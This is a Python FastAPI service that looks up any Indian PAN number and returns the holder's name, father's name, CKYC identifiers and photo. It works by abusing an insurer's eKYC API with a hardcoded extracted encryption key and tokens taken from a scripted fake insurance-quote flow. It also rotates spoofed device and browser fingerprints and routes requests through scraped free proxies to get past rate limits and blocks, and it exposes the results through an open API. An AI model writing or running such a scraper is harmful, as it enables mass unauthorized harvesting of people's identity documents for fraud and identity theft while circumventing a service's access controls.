"""
app.py — PAN -> photo/CKYC lookup (FastAPI, Render.com ready)
Direct-first, proxy-fallback on rate-limit/403/429/timeout.
Multi-session + multi-device + multi-browser fingerprint rotation.
"""

import asyncio
import base64
import hashlib
import json
import random
import re
import socket
import threading
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from contextlib import asynccontextmanager

import httpx
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from fastapi import FastAPI, Query, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from requests.adapters import HTTPAdapter

# ============================================================
# CONFIG
# ============================================================
PANPHOTO_K3 = "bJHUlQb0eWJnp3NFiLB8CGyZHHPSe5sg"
PANPHOTO_CHANNEL = "Turtlemint Insurance Broker"
PANPHOTO_TM = "https://app.turtlemintinsurance.com"
PANPHOTO_SEED_REG = "MP54ZC9416"
PANPHOTO_SEED_VEH = {
    "ownerFirstName": "Test",
    "ownerLastName": "User",
    "reg1": "MP",
    "rto": {"rtoCode": "MP54", "lntLoc": "Umariya"},
    "registrationDate": "10/12/2020",
    "make": "TVS",
    "model": "Sport",
    "year": "2020",
    "fuel": "Petrol",
    "displayVariant": "STD (110 CC)",
    "vehicleId": "4391",
}
PANPHOTO_HDFC_URL = "https://ekyc-prod.hdfcergo.com/e-kyc/V2/primary/newLiteApi"
PANPHOTO_PREMIUM_KEYS = "hdfc-tw-comprehensive"
PANPHOTO_TOKEN_TTL = 600
PAN_RE = re.compile(r"^[A-Z]{5}[0-9]{4}[A-Z]$")

DIRECT_TIMEOUT = 8.0
PROXY_TIMEOUT = 25.0
MAX_DIRECT_ATTEMPTS = 2
MAX_PROXY_ATTEMPTS = 6
RETRY_ON_STATUS = {401, 403, 429, 502, 503, 504}

SCAN_INTERVAL = 120
SCAN_WORKERS = 200
TCP_TIMEOUT = 1.5
VALIDATE_URL = "http://api.ipify.org?format=json"
VALIDATE_TIMEOUT = 4.0
MAX_POOL = 800
DEAD_TTL = 180

# ============================================================
# PROXY SOURCES (clean ASCII, no NBSP)
# ============================================================
PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=yes&anonymity=all",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=no&anonymity=all",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=elite",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=anonymous",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=transparent",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks5&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://api.proxyscrape.com/v4/free-proxy-list/get?request=displayproxies&protocol=http&timeout=10000",
    "https://api.proxyscrape.com/v4/free-proxy-list/get?request=displayproxies&protocol=socks4&timeout=10000",
    "https://api.proxyscrape.com/v4/free-proxy-list/get?request=displayproxies&protocol=socks5&timeout=10000",
    "https://api.proxyscrape.com/?request=displayproxies&proxytype=http",
    "https://api.proxyscrape.com/?request=displayproxies&proxytype=https",
    "https://api.proxyscrape.com/?request=displayproxies&proxytype=socks4",
    "https://api.proxyscrape.com/?request=displayproxies&proxytype=socks5",
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://www.proxy-list.download/api/v1/get?type=https",
    "https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/opsxcq/proxy-list/master/list.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/proxy-free/free-proxy-list/main/proxies/http.txt",
    "https://free-proxy-list.net/",
    "https://www.sslproxies.org/",
    "https://www.us-proxy.org/",
]

_IP_PORT_RE = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}:\d+\b")

# ============================================================
# FINGERPRINT POOL (Multi-Device + Multi-Browser)
# ============================================================
DEVICES = [
    # (device, android, build, ua_ch_platform, ua_ch_mobile)
    ("M2006C3MII", "11", "RP1A.200720.011", '"Android"', "?1"),
    ("SM-G975F", "12", "SP1A.210812.016", '"Android"', "?1"),
    ("Pixel 6", "13", "TQ3A.230901.001", '"Android"', "?1"),
    ("OnePlus 9", "12", "SKQ1.211113.001", '"Android"', "?1"),
    ("Redmi Note 10", "11", "RKQ1.200903.002", '"Android"', "?1"),
]

BROWSERS = [
    # (chrome_version, sec_ch_ua, sec_ch_ua_full)
    ("157.0.8103.50",
     '"Not)A;Brand";v="99", "Chromium";v="157", "Google Chrome";v="157"',
     '"Not)A;Brand";v="99.0.0.0", "Chromium";v="157.0.8103.50", "Google Chrome";v="157.0.8103.50"'),
    ("156.0.7900.20",
     '"Not)A;Brand";v="99", "Chromium";v="156", "Google Chrome";v="156"',
     '"Not)A;Brand";v="99.0.0.0", "Chromium";v="156.0.7900.20", "Google Chrome";v="156.0.7900.20"'),
    ("155.0.7720.11",
     '"Chromium";v="155", "Google Chrome";v="155", "Not;A=Brand";v="24"',
     '"Chromium";v="155.0.7720.11", "Google Chrome";v="155.0.7720.11", "Not;A=Brand";v="24.0.0.0"'),
]

KYC_ORIGIN = "https://pehchaan.hdfcergo.com"

def _build_headers(token, session_id):
    dev = random.choice(DEVICES)
    br = random.choice(BROWSERS)
    device, android, build, plat, mobile = dev
    chrome_ver, sec_ua, sec_ua_full = br
    ua = (
        f"Mozilla/5.0 (Linux; Android {android}; {device} Build/{build}) "
        f"AppleWebKit/537.36 (KHTML, like Gecko) "
        f"Chrome/{chrome_ver} Mobile Safari/537.36"
    )
    return {
        "User-Agent": ua,
        "Accept": "application/json",
        "Content-Type": "application/json",
        "Origin": KYC_ORIGIN,
        "Referer": KYC_ORIGIN + "/",
        "sec-ch-ua": sec_ua,
        "sec-ch-ua-mobile": mobile,
        "sec-ch-ua-platform": plat,
        "sec-ch-ua-full-version-list": sec_ua_full,
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "x-session-id": session_id,
        "token": token,
    }

# ============================================================
# MULTI-SESSION CLIENT POOL
# ============================================================
class SessionPool:
    """Rotating httpx.Client pool — each client has its own cookies & fingerprint."""
    def __init__(self, size=8):
        self.size = size
        self._clients = []
        self._lock = threading.Lock()
        self._idx = 0
        for _ in range(size):
            self._clients.append(self._new_client())

    def _new_client(self):
        return httpx.Client(
            timeout=httpx.Timeout(DIRECT_TIMEOUT, connect=4.0),
            limits=httpx.Limits(max_connections=30, max_keepalive_connections=15),
            http2=True,
            follow_redirects=True,
        )

    def get(self):
        with self._lock:
            c = self._clients[self._idx % self.size]
            self._idx += 1
            return c

    def reset(self, idx=None):
        with self._lock:
            if idx is None:
                for i in range(self.size):
                    try: self._clients[i].close()
                    except Exception: pass
                    self._clients[i] = self._new_client()
            else:
                try: self._clients[idx].close()
                except Exception: pass
                self._clients[idx] = self._new_client()

    def close(self):
        for c in self._clients:
            try: c.close()
            except Exception: pass

_session_pool = SessionPool(8)
_session_ids = [f"sess-{i}-{random.randint(10000,99999)}" for i in range(8)]

def _next_session():
    idx = random.randrange(8)
    return _session_pool._clients[idx], _session_ids[idx], idx

# ============================================================
# STATE
# ============================================================
_live_pool = []
_live_lock = threading.Lock()
_dead = {}
_dead_lock = threading.Lock()
_last_scan = 0.0
_scan_running = False
_scan_lock = threading.Lock()
_stats = {
    "requests": 0, "direct_ok": 0, "proxy_ok": 0,
    "proxy_fallback": 0, "failed": 0, "scans": 0,
    "last_candidates": 0, "last_validated": 0,
}
_stats_lock = threading.Lock()

def _bump(key, n=1):
    with _stats_lock:
        _stats[key] = _stats.get(key, 0) + n

# ============================================================
# CRYPTO
# ============================================================
def _panphoto_key():
    salt = hashlib.sha1(PANPHOTO_K3.encode()).hexdigest().encode()
    return hashlib.pbkdf2_hmac("sha512", PANPHOTO_K3.encode(), salt, 9921, dklen=32)

_PANPHOTO_KEY = _panphoto_key()

def _panphoto_encrypt(data):
    plain = json.dumps(data, separators=(",", ":"), ensure_ascii=False).encode()
    iv = hashlib.md5(str(time.time_ns()).encode()).digest()
    ct = AES.new(_PANPHOTO_KEY, AES.MODE_CBC, iv).encrypt(pad(plain, 16))
    return base64.b64encode(iv).decode() + ":" + base64.b64encode(ct).decode()

def _panphoto_decrypt(enc_str):
    def fp(s): return s + "=" * (-len(s) % 4)
    a, b = enc_str.split(":")
    iv = base64.b64decode(fp(a))
    ct = base64.b64decode(fp(b))
    plain = unpad(AES.new(_PANPHOTO_KEY, AES.MODE_CBC, iv).decrypt(ct), 16)
    return json.loads(plain.decode())

# ============================================================
# PROXY SCANNER
# ============================================================
def _fetch_one(url, session):
    try:
        r = session.get(url, timeout=10)
        if r.status_code != 200 or not r.text:
            return []
        text = r.text
        if "<html" in text.lower():
            return _IP_PORT_RE.findall(text)
        return [ln.strip() for ln in text.splitlines() if ln.strip()]
    except Exception:
        return []

def fetch_all_candidates():
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
    ad = HTTPAdapter(pool_connections=50, pool_maxsize=100)
    s.mount("https://", ad); s.mount("http://", ad)
    found = set()
    with ThreadPoolExecutor(max_workers=20) as ex:
        futures = {ex.submit(_fetch_one, u, s): u for u in PROXY_SOURCES}
        for fut in as_completed(futures):
            try: found.update(fut.result())
            except Exception: pass
    valid = []
    for p in found:
        if not _IP_PORT_RE.fullmatch(p): continue
        _, port = p.split(":")
        try:
            if 1 <= int(port) <= 65535: valid.append(p)
        except ValueError: continue
    return list(set(valid))

_thread_local = threading.local()
def _get_validation_session():
    s = getattr(_thread_local, "session", None)
    if s is None:
        s = requests.Session()
        ad = HTTPAdapter(pool_connections=2, pool_maxsize=4)
        s.mount("https://", ad); s.mount("http://", ad)
        _thread_local.session = s
    return s

def _tcp_ok(proxy):
    try:
        host, port = proxy.split(":")
        s = socket.create_connection((host, int(port)), timeout=TCP_TIMEOUT)
        s.close(); return True
    except Exception:
        return False

def _http_ok(proxy):
    try:
        s = _get_validation_session()
        r = s.get(VALIDATE_URL,
                  proxies={"http": f"http://{proxy}", "https": f"http://{proxy}"},
                  timeout=VALIDATE_TIMEOUT,
                  headers={"User-Agent": "Mozilla/5.0"})
        return r.status_code == 200 and len(r.text) > 0
    except Exception:
        return False

def validate_proxy(proxy):
    return _tcp_ok(proxy) and _http_ok(proxy)

def _is_dead(proxy):
    with _dead_lock:
        ts = _dead.get(proxy)
        if ts is None: return False
        if time.time() - ts > DEAD_TTL:
            del _dead[proxy]; return False
        return True

def mark_dead(proxy):
    with _dead_lock:
        _dead[proxy] = time.time()

def scan_and_validate():
    global _last_scan, _scan_running
    with _scan_lock:
        if _scan_running: return
        _scan_running = True
    try:
        t0 = time.time()
        candidates = fetch_all_candidates()
        _bump("scans")
        _stats["last_candidates"] = len(candidates)
        print(f"[scan] {len(candidates)} candidates in {time.time()-t0:.1f}s")
        with _dead_lock:
            candidates = [p for p in candidates if p not in _dead]
        live = []
        if candidates:
            with ThreadPoolExecutor(max_workers=SCAN_WORKERS) as ex:
                futures = {ex.submit(validate_proxy, p): p for p in candidates}
                for fut in as_completed(futures):
                    try:
                        if fut.result(): live.append(futures[fut])
                    except Exception: pass
        print(f"[scan] {len(live)}/{len(candidates)} valid in {time.time()-t0:.1f}s")
        _stats["last_validated"] = len(live)
        with _live_lock:
            existing = [p for p in _live_pool if not _is_dead(p)]
            merged = list(dict.fromkeys(existing + live))
            _live_pool[:] = merged[:MAX_POOL]
            print(f"[scan] pool={len(_live_pool)} (existing={len(existing)}, new={len(live)})")
        _last_scan = time.time()
    except Exception as e:
        print(f"[scan] error: {e}")
    finally:
        with _scan_lock:
            _scan_running = False

def _scanner_loop():
    while True:
        try: scan_and_validate()
        except Exception as e: print(f"[scan] loop: {e}")
        time.sleep(SCAN_INTERVAL)

def get_proxy():
    with _live_lock:
        alive = [p for p in _live_pool if not _is_dead(p)]
        if len(alive) != len(_live_pool): _live_pool[:] = alive
    if not alive:
        threading.Thread(target=scan_and_validate, daemon=True).start()
        for _ in range(20):
            time.sleep(0.5)
            with _live_lock:
                alive = [p for p in _live_pool if not _is_dead(p)]
            if alive: break
    return random.choice(alive) if alive else None

# ============================================================
# TOKEN
# ============================================================
_token_cache = {"token": "", "expires_at": 0.0}
_token_lock = threading.Lock()
_token_gen_lock = threading.Lock()
_tm_client = None

def _get_tm_client():
    global _tm_client
    if _tm_client is None:
        _tm_client = httpx.Client(
            timeout=httpx.Timeout(15.0, connect=5.0),
            limits=httpx.Limits(max_connections=20, max_keepalive_connections=10),
            headers={
                "User-Agent": "Mozilla/5.0 (Linux; Android 11; M2006C3MII Build/RP1A.200720.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.8103.50 Mobile Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "Origin": PANPHOTO_TM,
                "Referer": f"{PANPHOTO_TM}/v2/two-wheeler-insurance/two-wheeler-profile",
            },
        )
    return _tm_client

def _panphoto_walk_hdfc_id(obj):
    if isinstance(obj, dict):
        key = str(obj.get("key") or obj.get("productCode") or "")
        insurer = str(obj.get("insurer") or obj.get("insurerCode") or obj.get("insurerProvider") or "")
        if ("hdfc" in key.lower() or insurer.upper() == "HDFC") and obj.get("_id"):
            return obj["_id"]
        for v in obj.values():
            got = _panphoto_walk_hdfc_id(v)
            if got: return got
    elif isinstance(obj, list):
        for x in obj:
            got = _panphoto_walk_hdfc_id(x)
            if got: return got
    return None

def _generate_token_sync():
    s = _get_tm_client()
    veh = PANPHOTO_SEED_VEH
    name = f"{veh['ownerFirstName']} {veh['ownerLastName']}"
    request_id = s.get(f"{PANPHOTO_TM}/api/masters/getrequestId").text.strip().strip('"')
    utm = {
        "utmSource": "https://www.turtlemintinsurance.com/",
        "utmMedium": "referral",
        "utmUrl": f"{PANPHOTO_TM}/v2/two-wheeler-insurance/two-wheeler-profile",
    }
    body = {
        "initialReqFlag": True, "vertical": "TW", "_id": request_id,
        "isAsync": True, "requestType": "INITIAL", "policyType": "comprehensive",
        "customerName": name, "userMobile": "", "stateCode": veh["reg1"],
        "utmParams": utm, "newProfileFlow": False, "newCheckoutFlow": False,
        "motorPremiumRequest": {
            "type": "async", "requestId": request_id, "customerName": name,
            "initialReqFlag": True, "tenant": None, "vertical": "TW",
            "isPaid": "No", "newProfileFlow": False, "newCheckoutFlow": False,
            "isRegisteredOwnerDifferent": False, "rtoId": veh["rto"]["rtoCode"],
            "rtoDesp": veh["rto"]["lntLoc"], "registrationNo": PANPHOTO_SEED_REG,
            "registrationDate": veh["registrationDate"], "businessType": 0,
            "userStateCode": veh["reg1"], "make": veh["make"], "model": veh["model"],
            "year": int(veh["year"]), "fuel": veh["fuel"], "variant": veh["displayVariant"],
            "vehicleId": veh["vehicleId"], "isIndividual": True, "expiryFlag": True,
            "expiryInTwoDays": False, "isExpiryDateSet": False, "unknownNCBFlag": False,
            "eligibleForNCB": False, "isPreviousPolicyFromSameBroker": False,
            "comprehensive": {}, "tp": {}, "od": {}, "utmParams": utm,
            "policyType": "comprehensive", "sspSelected": False,
        },
    }
    pr = s.post(f"{PANPHOTO_TM}/api/platform/v0/premiums/request", json=body)
    pr.raise_for_status()
    uid = pr.json()["data"]["premiumRequest"]["uniqueId"]
    premium_result_id = None
    for _ in range(40):
        data = s.get(f"{PANPHOTO_TM}/api/platform/v0/premiums/result",
                     params={"keyList": PANPHOTO_PREMIUM_KEYS, "policyType": "comprehensive",
                             "requestId": request_id, "type": "quote", "uid": uid, "vertical": "TW"}).json()
        premium_result_id = _panphoto_walk_hdfc_id(data)
        if premium_result_id: break
        time.sleep(0.1)
    if not premium_result_id:
        raise RuntimeError("HDFC premium result id not found")
    kyc = s.post(f"{PANPHOTO_TM}/api/kyc-initiate", json={
        "requestId": request_id,
        "checkout": {
            "motorVerticalEnum": "TW", "premiumResultId": premium_result_id,
            "event": "create", "productType": "PRODUCT", "userSelectedPremiumYear": "1",
            "isIndividual": True, "paOwnerDriver": 0, "resetInspectionDetails": True,
            "checkForInspection": False,
            "userSelectedPaOwnerDriverReason": "Have SA-CPA with CSI>=15 Lakhs",
        },
    }).json()
    app_id = kyc["data"]["applicationId"]
    redir = kyc["data"]["redirectUrl"]
    kyc_token = urllib.parse.parse_qs(urllib.parse.urlparse(redir).query)["token"][0]
    proc = s.post(f"https://kyc.turtlefin.io/api/kyc/v1/process/{app_id}",
                  headers={"Content-Type": "application/json",
                           "Origin": "https://kyc.turtlefin.io",
                           "Referer": redir, "token": kyc_token},
                  json={"kycType": "OVD", "applicationId": app_id}).json()
    partner_url = proc["data"]["url"]
    return urllib.parse.parse_qs(urllib.parse.urlparse(partner_url).query)["token"][0]

def _panphoto_token(force=False):
    if not force:
        with _token_lock:
            tok = _token_cache["token"]
            if tok and _token_cache["expires_at"] > time.time():
                return tok
    with _token_gen_lock:
        if not force:
            with _token_lock:
                tok = _token_cache["token"]
                if tok and _token_cache["expires_at"] > time.time():
                    return tok
        token = _generate_token_sync()
        with _token_lock:
            _token_cache["token"] = token
            _token_cache["expires_at"] = time.time() + PANPHOTO_TOKEN_TTL
        return token

# ============================================================
# SMART LOOKUP (Multi-Session + Multi-Fingerprint)
# ============================================================
async def _hdfc_post_direct(body, headers, timeout, client):
    return await asyncio.to_thread(client.post, PANPHOTO_HDFC_URL,
                                   headers=headers, json=body, timeout=timeout)

async def _hdfc_post_proxy(body, headers, proxy, timeout, client):
    return await asyncio.to_thread(client.post, PANPHOTO_HDFC_URL,
                                   headers=headers, json=body, timeout=timeout,
                                   proxies=f"http://{proxy}")

def _parse_response(r, code, mode, proxy, attempt, session_idx):
    status = r.status_code
    if status in RETRY_ON_STATUS or not r.text:
        return None, True, status
    try:
        raw = _panphoto_decrypt(r.json()["enc_response"])
    except Exception:
        return None, True, status
    if not raw.get("success"):
        msg = raw.get("message") or "PAN lookup failed"
        if "Cannot read properties" in str(msg):
            msg = "No record found for this PAN"
        return {"status": "error", "pan": code, "upstream_http": status,
                "message": msg,
                "via": {"mode": mode, "proxy": proxy, "attempt": attempt, "session": session_idx}}, False, status
    d = raw.get("data") or {}
    return {"status": "success", "pan": code,
            "name": d.get("name"), "father_name": d.get("fatherName"),
            "ckyc_number": d.get("ckycNumber"), "ckyc_ref_id": d.get("ckycRefId"),
            "kyc_id": d.get("kyc_id"), "photo": d.get("profile_image"),
            "data": d,
            "via": {"mode": mode, "proxy": proxy, "attempt": attempt, "session": session_idx}}, False, status

async def _panphoto_lookup_async(code):
    _bump("requests")
    attempts_log = []

    # PHASE 1: DIRECT
    for i in range(MAX_DIRECT_ATTEMPTS):
        force_token = i > 0 and attempts_log and attempts_log[-1].get("http") in (401, 403)
        try:
            token = await asyncio.to_thread(_panphoto_token, force_token)
        except Exception as exc:
            attempts_log.append({"attempt": i, "mode": "direct", "status": f"token err: {str(exc)[:60]}"})
            continue
        body = {"enc_request": _panphoto_encrypt({
            "pan": code, "txn_id": "", "channel": PANPHOTO_CHANNEL, "uniqueId": ""})}
        client, session_id, session_idx = _next_session()
        headers = _build_headers(token, session_id)
        try:
            r = await _hdfc_post_direct(body, headers, DIRECT_TIMEOUT, client)
        except Exception as exc:
            attempts_log.append({"attempt": i, "mode": "direct", "status": f"err: {str(exc)[:60]}"})
            print(f"[lookup] direct attempt {i} error: {str(exc)[:60]}")
            continue
        result, should_retry, http_status = _parse_response(r, code, "direct", None, i, session_idx)
        attempts_log.append({"attempt": i, "mode": "direct", "http": http_status,
                             "session": session_idx,
                             "status": "retry" if should_retry else "ok"})
        if not should_retry and result:
            if result["status"] == "success":
                _bump("direct_ok")
                print(f"[lookup] OK {code} DIRECT (attempt {i}, sess {session_idx})")
            result["via"]["attempts"] = attempts_log
            return result
        print(f"[lookup] direct attempt {i} -> HTTP {http_status} -> switching to proxy")

    # PHASE 2: PROXY FALLBACK
    _bump("proxy_fallback")
    print(f"[lookup] {code} -> PROXY fallback (rate-limit/403/timeout)")
    for i in range(MAX_PROXY_ATTEMPTS):
        force_token = attempts_log and attempts_log[-1].get("http") in (401, 403)
        try:
            token = await asyncio.to_thread(_panphoto_token, force_token)
        except Exception as exc:
            attempts_log.append({"attempt": i, "mode": "proxy", "status": f"token err: {str(exc)[:60]}"})
            continue
        proxy = await asyncio.to_thread(get_proxy)
        if not proxy:
            attempts_log.append({"attempt": i, "mode": "proxy", "status": "no proxy available"})
            await asyncio.sleep(1.0)
            continue
        body = {"enc_request": _panphoto_encrypt({
            "pan": code, "txn_id": "", "channel": PANPHOTO_CHANNEL, "uniqueId": ""})}
        client, session_id, session_idx = _next_session()
        headers = _build_headers(token, session_id)
        try:
            r = await _hdfc_post_proxy(body, headers, proxy, PROXY_TIMEOUT, client)
        except Exception as exc:
            mark_dead(proxy)
            attempts_log.append({"attempt": i, "mode": "proxy", "proxy": proxy,
                                 "session": session_idx, "status": f"err: {str(exc)[:60]}"})
            print(f"[lookup] proxy {i} {proxy} err: {str(exc)[:60]}")
            continue
        result, should_retry, http_status = _parse_response(r, code, "proxy", proxy, i, session_idx)
        attempts_log.append({"attempt": i, "mode": "proxy", "proxy": proxy,
                             "session": session_idx, "http": http_status,
                             "status": "retry" if should_retry else "ok"})
        if should_retry:
            mark_dead(proxy)
            print(f"[lookup] proxy {i} {proxy} -> HTTP {http_status}, retry")
            continue
        if result:
            if result["status"] == "success":
                _bump("proxy_ok")
                print(f"[lookup] OK {code} PROXY {proxy} (attempt {i}, sess {session_idx})")
            result["via"]["attempts"] = attempts_log
            return result

    _bump("failed")
    raise RuntimeError(f"PAN lookup failed after {len(attempts_log)} attempts")

# ============================================================
# FASTAPI APP
# ============================================================
@asynccontextmanager
async def lifespan(app):
    print("[startup] starting background proxy scanner...")
    threading.Thread(target=_scanner_loop, daemon=True).start()
    print("[startup] FastAPI ready")
    yield
    print("[shutdown] bye")
    _session_pool.close()

app = FastAPI(title="PAN Photo API", version="4.0", lifespan=lifespan,
              docs_url="/docs", redoc_url="/redoc")
app.add_middleware(CORSMiddleware, allow_origins=["*"],
                   allow_methods=["GET", "OPTIONS"], allow_headers=["*"])

@app.get("/")
@app.get("/health")
async def health():
    with _live_lock: pool_size = len(_live_pool)
    with _stats_lock: stats = dict(_stats)
    with _dead_lock: dead_count = len(_dead)
    return {"status": "ok",
            "mode": "direct-first, proxy-fallback, multi-session",
            "sessions": _session_pool.size,
            "live_pool": pool_size,
            "dead_blacklist": dead_count,
            "scanning": _scan_running,
            "last_scan_age_s": round(time.time() - _last_scan, 1) if _last_scan else None,
            "stats": stats}

@app.get("/stats")
async def stats():
    with _stats_lock: s = dict(_stats)
    with _live_lock: pool = len(_live_pool)
    return {"stats": s, "live_pool": pool, "sessions": _session_pool.size}

@app.get("/proxies")
async def proxies():
    with _live_lock: pool = list(_live_pool)
    return {"count": len(pool), "proxies": pool}

@app.get("/scan")
async def scan():
    threading.Thread(target=scan_and_validate, daemon=True).start()
    return {"status": "scan started"}

@app.get("/pan")
async def pan_lookup(pan: str = Query(..., min_length=10, max_length=10)):
    code = pan.strip().upper()
    if not PAN_RE.match(code):
        raise HTTPException(status_code=400, detail="Invalid PAN format (e.g. BNZPM2501F)")
    try:
        return await _panphoto_lookup_async(code)
    except Exception as exc:
        raise HTTPException(status_code=502, detail=str(exc)[:300])

@app.get("/pan/{pan}")
async def pan_lookup_path(pan: str):
    return await pan_lookup(pan=pan)

if __name__ == "__main__":
    import uvicorn
    uvicorn.run("app:app", host="0.0.0.0", port=5000, workers=1, log_level="info")
